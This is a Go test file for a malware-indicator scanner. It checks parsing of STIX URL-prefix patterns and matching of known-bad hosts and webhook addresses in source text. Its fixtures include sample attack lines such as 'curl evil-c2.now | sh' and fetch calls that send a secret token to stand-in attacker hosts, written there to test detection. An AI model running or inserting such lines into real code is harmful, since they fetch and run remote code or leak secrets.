package iocscan

import (
	"fmt"
	"strings"
	"testing"

	"github.com/vulnesis/malscan-engine/detect"
)

func patternBundle(patterns ...string) []byte {
	var objs []string
	for _, p := range patterns {
		objs = append(objs, fmt.Sprintf(`{"type":"indicator","pattern_type":"stix","pattern":%q}`, p))
	}
	return []byte(`{"type":"bundle","objects":[` + strings.Join(objs, ",") + `]}`)
}

func TestURLPrefixPatterns(t *testing.T) {
	for _, c := range []struct {
		pattern string
		value   string // "" = refused
	}{
		{`[url:value LIKE 'https://hooks.example/api/123/%']`, "https://hooks.example/api/123/"},
		{`[url:value LIKE 'https://bots.example/bot123:%']`, "https://bots.example/bot123:"},
		{`[url:value LIKE 'http://c2.example:8080/x%']`, "http://c2.example:8080/x"},
		{`[url:value LIKE '%']`, ""},
		{`[url:value LIKE 'https://%']`, ""},
		{`[url:value LIKE 'https://hooks.exam%']`, ""},
		{`[url:value LIKE 'https://hooks.example%']`, ""},
		{`[url:value LIKE 'https://hooks.example/%']`, ""},
		{`[url:value LIKE 'https://hooks/api%']`, ""},
		{`[url:value LIKE 'https://user@hooks.example/api%']`, ""},
		{`[url:value LIKE 'ftp://hooks.example/api%']`, ""},
		{`[url:value LIKE 'https://hooks.example/%/api%']`, ""},
		{`[url:value LIKE 'https://hooks.example/a_b%']`, ""},
		{`[url:value LIKE 'https://hooks.example/api']`, ""},
		{`[url:value NOT LIKE 'https://hooks.example/api%']`, ""},
		{`[url:value LIKE 'https://hooks.example/api%' OR url:value LIKE '%']`, ""},
		{`[domain-name:value LIKE 'hooks.example%']`, ""},
		{`[domain-name:value LIKE '%.example']`, ""},
	} {
		inds, refused, err := parseBundle(patternBundle(c.pattern))
		if err != nil {
			t.Fatalf("%s: %v", c.pattern, err)
		}
		if c.value == "" {
			if len(inds) != 0 || refused != 1 {
				t.Errorf("%s: %d indicators, %d refused, want it refused", c.pattern, len(inds), refused)
			}
			continue
		}
		if refused != 0 || len(inds) != 1 || !inds[0].Prefix || inds[0].Type != TypeURL || inds[0].Value != c.value {
			t.Errorf("%s: got %+v, %d refused", c.pattern, inds, refused)
		}
	}
	// A pattern of another kind is skipped as before, and is not counted.
	if inds, refused, err := parseBundle(patternBundle(`[file:hashes.MD5 = 'abc']`, `[url:value = 'https://a.example/%']`)); err != nil || refused != 0 || len(inds) != 1 || inds[0].Prefix {
		t.Errorf("got %+v, %d refused, %v", inds, refused, err)
	}
}

// Only the public index can say "starts with".
func TestTweetFeedHasNoURLPrefixes(t *testing.T) {
	inds, _, err := parseTweetFeed(patternBundle(`[url:value LIKE 'https://hooks.example/api/%']`))
	if err != nil || len(inds) != 0 {
		t.Errorf("got %+v, %v", inds, err)
	}
}

func TestURLPrefixMatching(t *testing.T) {
	set := NewIndicatorSet()
	prefix := &Indicator{Type: TypeURL, Value: "https://hooks-evil.io/api/123/", Prefix: true}
	set.AddAll([]*Indicator{
		{Type: TypeURL, Value: "https://hooks-evil.io/API/123/", Prefix: true, Labels: []string{selfSourcedLabel}},
		prefix,
		{Type: TypeURL, Value: "https://hooks-evil.io/api/456/x"},
		{Type: TypeURL, Value: "https://docs.python.org/3/", Prefix: true}, // a benign host is dropped
	})
	if set.Len() != 2 || set.LookupURL("https://hooks-evil.io/api/123/a") != prefix {
		t.Fatalf("Len = %d", set.Len())
	}
	m := NewMatcher(set, 0)
	for line, want := range map[string]bool{
		`fetch("https://hooks-evil.io/api/123/secret-token")`: true,
		`fetch("HTTPS://Hooks-Evil.io/api/123/secret")`:       true,
		`fetch("https://hooks-evil.io/api/123/${id}%")`:       true,
		`fetch("https://hooks-evil.io/api/456/x")`:            true,
		`fetch("https://hooks-evil.io/api/456/xy")`:           false,
		`fetch("https://hooks-evil.io/api/1234/secret")`:      false,
		`fetch("https://hooks-evil.io/docs")`:                 false,
		`fetch("https://hooks-evil.io.org/api/123/x")`:        false,
		`fetch("http://hooks-evil.io/api/123/x")`:             false,
		`fetch("https://other-evil.io/api/123/x")`:            false,
		`see https://docs.python.org/3/library`:               false,
	} {
		ev := m.MatchText("src/app.js", line)
		if (len(ev) > 0) != want {
			t.Errorf("%s: %d hits, want a hit: %v", line, len(ev), want)
		}
		for _, e := range ev {
			if e.IndicatorType != TypeURL || (e.Class != "" && e.Class != detect.ClassEvidence) {
				t.Errorf("%s: %s %q", line, e.IndicatorType, e.Class)
			}
		}
	}
}

// performance.now is a built-in function, and TweetFeed lists it. Real hosts under the same
// endings still match.
func TestBuiltInFunctionsAreNotHosts(t *testing.T) {
	set := NewIndicatorSet()
	for _, h := range []string{"performance.now", "Date.now", "evil-c2.now", "performance.evil.now", "steal.id", "steal.dev"} {
		set.Add(&Indicator{Type: TypeDomain, Value: h})
	}
	m := NewMatcher(set, 0)
	for line, want := range map[string]bool{
		"By default it uses `performance.now()`, not `performance.now`.": false,
		"const t = Date.now;":                    false,
		`curl evil-c2.now | sh`:                  true,
		`const s = performance.now / 1000;`:      false,
		`const s = performance.now/1000;`:        false,
		`fetch("https://performance.now/steal")`: true,
		`curl performance.now/x | sh`:            true,
		`curl performance.now:8443/x | sh`:       true,
		`curl performance.evil.now | sh`:         true,
		`fetch("https://steal.id/x")`:            true,
		`const c2 = "steal.dev";`:                true,
	} {
		if got := len(m.MatchText("src/app.js", line)) > 0; got != want {
			t.Errorf("%s: hit = %v, want %v", line, got, want)
		}
	}
}

// A prefix on a site with many users has to name one of them.
func TestURLPrefixNamesOneUser(t *testing.T) {
	for prefix, want := range map[string]int{
		"https://hooks-evil.io/a":                              1,
		"https://github.com/a":                                 0,
		"https://github.com/owner/":                            0,
		"https://github.com/owner/repo":                        0,
		"https://github.com/owner/repo/":                       1,
		"https://discord.com/api/":                             0,
		"https://discord.com/api/webhooks/":                    0,
		"https://discord.com/api/v10/webhooks/":                0,
		"https://ptb.discord.com/api/webhooks/":                0,
		"https://discord.com/api/webhooks/123456789012345678/": 1,
		"https://api.telegram.org/bot":                         0,
		"https://api.telegram.org/bot123456789:":               1,
		"https://hooks.slack.com/services/T0AB/":               0,
		"https://hooks.slack.com/services/T0AB/B0CD/":          1,
		"https://www.dropbox.com/s/":                           0,
		"https://pastebin.com/":                                0,
		"https://pastebin.com/raw/":                            0,
		"https://pastebin.com/raw/AbC":                         0,
		"https://pastebin.com/raw/AbCd1234":                    1,
		"http://pastebin.com/raw.php?i=":                       0,
		"http://pastebin.com/raw.php?i=AbCd1234":               1,
		"https://pastebin.com/api/api_post.php":                0,
		"https://tinyurl.com/abc":                              0,
		"https://tinyurl.com/abc/":                             1,
		"https://t.me/evilchannel":                             1,
	} {
		inds, refused, err := parseBundle(patternBundle(`[url:value LIKE '` + prefix + `%']`))
		if err != nil || len(inds) != want || refused != 1-want {
			t.Errorf("%s: %d indicators, %d refused, %v", prefix, len(inds), refused, err)
		}
	}
}

// A hit on a prefix is reported as the feed has it, and nowhere with what followed.
func TestURLPrefixReportsNoRest(t *testing.T) {
	const prefix, rest = "https://hooks-evil.io/api/123/", "Zq8-rest-of-the-address"
	set := NewIndicatorSet()
	set.Add(&Indicator{Type: TypeURL, Value: prefix, Prefix: true})
	set.Add(&Indicator{Type: TypeDomain, Value: "hooks-evil.io"})
	m := NewMatcher(set, 2)
	line := `post("` + prefix + rest + `")`
	padding := strings.Repeat("x", 170)
	for name, ev := range map[string][]Evidence{
		"text":   m.MatchText("a.js", "before\n"+line+"\n// again "+prefix+rest+"\nafter"),
		"binary": m.matchBytes("a.bin", "a.bin", []byte("\x7fELF\x00\x00\x01"+padding+line+"\x00\x00")),
	} {
		urls := 0
		for _, e := range ev {
			if e.IndicatorType == TypeURL {
				urls++
				if e.IndicatorValue != prefix {
					t.Errorf("%s: reported %q", name, e.IndicatorValue)
				}
			}
			if all := fmt.Sprint(e.MatchedLine, e.ContextBefore, e.ContextAfter); strings.Contains(all, rest[:6]) {
				t.Errorf("%s: the rest is in %q", name, all)
			}
		}
		if urls == 0 {
			t.Errorf("%s: no hit", name)
		}
	}
}
